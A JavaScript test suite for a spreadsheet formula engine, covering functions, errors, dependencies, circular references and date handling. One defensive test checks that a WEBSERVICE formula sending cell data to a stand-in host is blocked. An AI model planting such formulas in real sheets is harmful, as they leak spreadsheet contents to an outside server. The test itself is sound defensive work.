// formula columns: the answers a sheet gives, checked by hand and against Excel's own documentation
import { test } from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import vm from 'node:vm';
const box = vm.createContext({ console });
for (const f of ['../vendor/formula/engine.js', '../formulas.js']) vm.runInContext(fs.readFileSync(new URL(f, import.meta.url), 'utf8'), box);
const F = vm.runInContext('Formulas', box);
const ROWS = [['apple', '10', '3.5', '2026-12-20', true, null], ['Banana', '-4', '2', '2026-01-31', false, null], ['cherry', '0', '7', '2024-02-29', true, 'note']];
const of = (...fs_) => { const wide = ROWS.map((r, i) => [...r, ...(i ? fs_.map(() => null) : fs_.map((x) => F.formula(x)))]); return F.table(wide)[0].slice(6); };
const is = (x, want) => { const [v] = of(x); if (typeof want === 'number') assert.ok(Math.abs(v - want) < 1e-6, `${x}: ${JSON.stringify(v)}`); else assert.deepEqual(v && typeof v === 'object' ? v.value : v, want, x); };

test('sums, comparisons, words, dates and lookups', () => {
  for (const [x, want] of [['1+2', 3], ['B1*C1', 35], ['A1&"-"&B1', 'apple-10'], ['A1="APPLE"', true], ['A1<>A2', true], ['B1>B2', true], ['F1=""', true], ['IF(F1="","none",F1)', 'none'], ['IF(B1>5,"yes","no")', 'yes'],
    ['IFS(B1>20,"a",B1>5,"b")', 'b'], ['SWITCH(B1,10,"ten","other")', 'ten'], ['SUM(B1:B3)', 6], ['AVERAGE(B1:B3)', 2], ['COUNTA(F1:F3)', 1], ['MEDIAN(B1:B3)', 0], ['ROUND(C1*1.234,2)', 4.32], ['INT(-3.5)', -4], ['MOD(-3,2)', 1],
    ['UPPER(A1)', 'APPLE'], ['TRIM("  a  b ")', 'a b'], ['SEARCH("P",A1)', 2], ['SUBSTITUTE(A2,"a","o",2)', 'Banona'], ['TEXTJOIN(", ",TRUE,A1:A3)', 'apple, Banana, cherry'], ['TEXT(1234.5,"#,##0.00")', '1,234.50'], ['TEXT(D1,"yyyy-mm-dd")', '2026-12-20'], ['VALUE("12")', 12],
    ['YEAR(D1)', 2026], ['WEEKDAY(D1)', 1], ['DATE(2026,12,31)-D1', 11], ['DAYS(D1,D2)', 323], ['TEXT(EDATE(D2,1),"yyyy-mm-dd")', '2026-02-28'], ['TEXT(EOMONTH(D2,1),"yyyy-mm-dd")', '2026-02-28'], ['NETWORKDAYS(D2,D1)', 230],
    ['SUMIF(B1:B3,">0")', 10], ['COUNTIFS(B1:B3,">=0",C1:C3,">3")', 2], ['VLOOKUP("cherry",A1:C3,3,FALSE)', 7], ['MATCH("cherry",A1:A3,0)', 3], ['STDEV(B1:B3)', 7.211102551], ['PMT(0.05/12,360,200000)', -1073.643246], ['IFERROR(1/0,"bad")', 'bad']]) is(x, want);
});
test('an error is an object that names itself, never a number', () => { for (const [x, want] of [['1/0', '#DIV/0!'], ['NOSUCH(1)', '#NAME?'], ['A1+1', '#VALUE!'], ['SQRT(-1)', '#NUM!'], ['1+', '#ERROR!']]) is(x, want); });
test('one formula reads another\'s answer, in either order, and an error is passed on', () => {
  const v = F.table([['2', F.formula('C1*10'), F.formula('A1+1'), F.formula('1/0'), F.formula('D1+1'), F.formula('IFERROR(D1,5)')]])[0];
  assert.deepEqual([v[1], v[2], v[4].value, v[5]], [30, 3, '#DIV/0!', 5]);
});
test('a circle is an error and ends', () => { const v = F.table([[F.formula('B1+1'), F.formula('A1+1'), F.formula('C1')]])[0]; for (const x of v) assert.equal(typeof x, 'object'); });
test('a long chain of formulas is followed', () => { const n = 3000, rows = Array.from({ length: n }, (_, i) => [i === n - 1 ? '1' : F.formula(`A${i + 2}+1`)]); assert.equal(F.table(rows)[0][0], n); });
test('TODAY is the day here', () => { const d = new Date(), here = `${d.getFullYear()}-${String(d.getMonth() + 1).padStart(2, '0')}-${String(d.getDate()).padStart(2, '0')}`; is('TEXT(TODAY(),"yyyy-mm-dd")', here); });
test('a formula cannot reach the network', () => {
  let asked = 0; box.fetch = () => { asked++; return Promise.resolve({}); };
  try { is('WEBSERVICE("https://a.example/"&A1)', '#NAME?'); is('webservice("https://a.example")', '#NAME?'); is('_xlfn.WEBSERVICE("https://a.example")', '#NAME?'); assert.equal(asked, 0); } finally { delete box.fetch; }
});
